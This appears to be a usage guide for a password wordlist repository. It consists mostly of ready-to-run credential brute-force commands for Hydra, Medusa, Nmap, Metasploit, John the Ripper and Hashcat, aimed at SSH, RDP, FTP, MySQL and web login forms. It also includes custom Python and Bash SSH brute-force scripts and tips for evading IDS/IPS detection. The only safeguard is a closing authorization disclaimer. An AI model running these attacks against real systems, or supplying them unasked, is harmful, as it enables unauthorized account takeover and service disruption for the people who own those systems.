# Usage Guide

Practical examples for using these wordlists with common security testing tools.

## Table of Contents

- [Hydra Examples](#hydra-examples)
- [Medusa Examples](#medusa-examples)
- [Nmap NSE Scripts](#nmap-nse-scripts)
- [John the Ripper](#john-the-ripper)
- [Hashcat](#hashcat)
- [Metasploit](#metasploit)
- [Custom Scripts](#custom-scripts)

---

## Hydra Examples

### SSH Brute Force

```bash
# Basic SSH attack
hydra -L usernames.txt -P ssh_passwd.txt ssh://192.168.1.100

# With specific username
hydra -l root -P ssh_passwd.txt ssh://192.168.1.100

# With output file and verbose mode
hydra -L usernames.txt -P ssh_passwd.txt ssh://192.168.1.100 -o ssh_results.txt -V

# With 16 parallel tasks
hydra -L usernames.txt -P ssh_passwd.txt -t 16 ssh://192.168.1.100

# Resume from saved state
hydra -R hydra.restore
```

### RDP Brute Force

```bash
# Basic RDP attack
hydra -L usernames.txt -P rdp_passlist.txt rdp://192.168.1.100

# With specific username (Administrator)
hydra -l Administrator -P rdp_passlist.txt rdp://192.168.1.100

# With domain specification
hydra -L usernames.txt -P rdp_passlist.txt rdp://192.168.1.100/DOMAIN

# Exit on first valid credential found
hydra -L usernames.txt -P rdp_passlist.txt rdp://192.168.1.100 -f
```

### FTP Brute Force

```bash
# Basic FTP attack
hydra -L usernames.txt -P passlist.txt ftp://192.168.1.100

# With specific port
hydra -L usernames.txt -P passlist.txt ftp://192.168.1.100:2121
```

### HTTP Form Brute Force

```bash
# POST form
hydra -L usernames.txt -P passlist.txt 192.168.1.100 http-post-form "/login:username=^USER^&password=^PASS^:F=incorrect"

# GET form
hydra -L usernames.txt -P passlist.txt 192.168.1.100 http-get-form "/login:username=^USER^&password=^PASS^:F=incorrect"
```

---

## Medusa Examples

### SSH Brute Force

```bash
# Basic SSH attack
medusa -H targets.txt -U usernames.txt -P ssh_passwd.txt -M ssh

# Single target, single user
medusa -h 192.168.1.100 -u root -P ssh_passwd.txt -M ssh

# With 4 parallel hosts and 8 parallel threads
medusa -h 192.168.1.100 -U usernames.txt -P ssh_passwd.txt -M ssh -t 8 -T 4

# With output file
medusa -h 192.168.1.100 -U usernames.txt -P ssh_passwd.txt -M ssh -O ssh_medusa.txt
```

### RDP Brute Force

```bash
# Basic RDP attack
medusa -h 192.168.1.100 -U usernames.txt -P rdp_passlist.txt -M rdp

# With specific user
medusa -h 192.168.1.100 -u Administrator -P rdp_passlist.txt -M rdp
```

### MySQL Brute Force

```bash
# Basic MySQL attack
medusa -h 192.168.1.100 -U usernames.txt -P passlist.txt -M mysql

# Against specific database
medusa -h 192.168.1.100 -u root -P passlist.txt -M mysql -m DATABASE:testdb
```

---

## Nmap NSE Scripts

### SSH Brute Force

```bash
# Basic SSH brute force
nmap -p 22 --script ssh-brute --script-args userdb=usernames.txt,passdb=ssh_passwd.txt 192.168.1.100

# With limited attempts
nmap -p 22 --script ssh-brute --script-args userdb=usernames.txt,passdb=ssh_passwd.txt,ssh-brute.timeout=4s 192.168.1.100
```

### RDP Brute Force

```bash
# Basic RDP brute force
nmap -p 3389 --script rdp-brute --script-args userdb=usernames.txt,passdb=rdp_passlist.txt 192.168.1.100
```

### FTP Brute Force

```bash
# Basic FTP brute force
nmap -p 21 --script ftp-brute --script-args userdb=usernames.txt,passdb=passlist.txt 192.168.1.100
```

---

## John the Ripper

### Wordlist Mode

```bash
# Basic wordlist attack
john --wordlist=passlist.txt hashes.txt

# With rules applied
john --wordlist=passlist.txt --rules hashes.txt

# Against specific hash type
john --wordlist=passlist.txt --format=raw-md5 hashes.txt

# Using SSH password list
john --wordlist=ssh_passwd.txt --format=sha512crypt shadow.txt
```

### Combining Wordlists

```bash
# Merge multiple wordlists
cat passlist.txt ssh_passwd.txt rdp_passlist.txt | sort -u > combined.txt
john --wordlist=combined.txt hashes.txt
```

---

## Hashcat

### Dictionary Attack

```bash
# Basic dictionary attack (MD5)
hashcat -m 0 -a 0 hashes.txt passlist.txt

# SHA-256
hashcat -m 1400 -a 0 hashes.txt passlist.txt

# NTLM (Windows)
hashcat -m 1000 -a 0 hashes.txt passlist.txt

# With rules
hashcat -m 0 -a 0 hashes.txt passlist.txt -r rules/best64.rule
```

### Combination Attack

```bash
# Combine username + password
hashcat -m 0 -a 1 hashes.txt usernames.txt passlist.txt
```

---

## Metasploit

### SSH Brute Force

```bash
use auxiliary/scanner/ssh/ssh_login
set RHOSTS 192.168.1.100
set USER_FILE usernames.txt
set PASS_FILE ssh_passwd.txt
set THREADS 10
run
```

### RDP Brute Force

```bash
use auxiliary/scanner/rdp/rdp_scanner
set RHOSTS 192.168.1.100
set USER_FILE usernames.txt
set PASS_FILE rdp_passlist.txt
run
```

### FTP Brute Force

```bash
use auxiliary/scanner/ftp/ftp_login
set RHOSTS 192.168.1.100
set USER_FILE usernames.txt
set PASS_FILE passlist.txt
set THREADS 5
run
```

---

## Custom Scripts

### Python - SSH Brute Force

```python
import paramiko
import sys

def ssh_brute(host, username, password):
    try:
        client = paramiko.SSHClient()
        client.set_missing_host_key_policy(paramiko.AutoAddPolicy())
        client.connect(host, username=username, password=password, timeout=3)
        client.close()
        return True
    except:
        return False

host = "192.168.1.100"
users = open("usernames.txt").readlines()
passwords = open("ssh_passwd.txt").readlines()

for user in users:
    for password in passwords:
        user = user.strip()
        password = password.strip()
        if ssh_brute(host, user, password):
            print(f"[+] Found: {user}:{password}")
            sys.exit(0)
```

### Bash - Simple Loop

```bash
#!/bin/bash

HOST="192.168.1.100"
USER_FILE="usernames.txt"
PASS_FILE="ssh_passwd.txt"

while read user; do
    while read pass; do
        sshpass -p "$pass" ssh -o StrictHostKeyChecking=no "$user@$HOST" exit 2>/dev/null
        if [ $? -eq 0 ]; then
            echo "[+] Found: $user:$pass"
            exit 0
        fi
    done < "$PASS_FILE"
done < "$USER_FILE"
```

### Python - Password List Analysis

```python
# Analyze password patterns
from collections import Counter

passwords = open("passlist.txt").readlines()

# Length distribution
lengths = [len(p.strip()) for p in passwords]
print("Length Distribution:")
for length, count in Counter(lengths).most_common(10):
    print(f"  {length} chars: {count} passwords")

# Common prefixes
prefixes = [p[:2].strip() for p in passwords if len(p) >= 2]
print("\nTop 10 Prefixes:")
for prefix, count in Counter(prefixes).most_common(10):
    print(f"  '{prefix}': {count} passwords")
```

---

## Best Practices

### 1. Rate Limiting

Always use appropriate delays to avoid:
- Account lockouts
- IDS/IPS detection
- Network flooding
- Service disruption

```bash
# Hydra with delays
hydra -L users.txt -P pass.txt -W 30 -t 4 ssh://192.168.1.100
```

### 2. Targeted Testing

Use appropriate wordlists for the service:
- RDP → `rdp_passlist.txt`
- SSH → `ssh_passwd.txt`
- Routers → Extract from `router_default_password.md`

### 3. Logging

Always maintain logs of your testing:

```bash
# Log all attempts
hydra -L users.txt -P pass.txt ssh://192.168.1.100 -o results.txt -V > hydra.log 2>&1
```

### 4. Credential Validation

After finding credentials, validate them properly:

```bash
# Verify SSH access
ssh username@host

# Verify RDP access
rdesktop host

# Document findings
echo "host:username:password" >> validated_creds.txt
```

---

## Performance Optimization

### Wordlist Optimization

```bash
# Remove duplicates
sort -u passlist.txt > passlist_unique.txt

# Sort by length (shorter first)
awk '{print length, $0}' passlist.txt | sort -n | cut -d' ' -f2- > passlist_sorted.txt

# Extract top N passwords
head -n 10000 passlist.txt > top10k.txt
```

### Parallel Processing

```bash
# GNU Parallel with Hydra
parallel -j 4 hydra -l {} -P passlist.txt ssh://192.168.1.100 :::: usernames.txt

# Split wordlist for parallel jobs
split -n 4 passlist.txt chunk_
```

---

## Troubleshooting

### Common Issues

**Problem**: Too many authentication failures
**Solution**: Reduce thread count, add delays

**Problem**: Connection timeouts
**Solution**: Increase timeout values, check network connectivity

**Problem**: Account lockouts
**Solution**: Use smaller wordlists, implement delays, check lockout policies

**Problem**: No results found
**Solution**: Try different wordlists, verify target service, check credentials manually

---

Last Updated: 2025-11-16
⚠️ **Always ensure you have proper authorization before conducting any security testing**
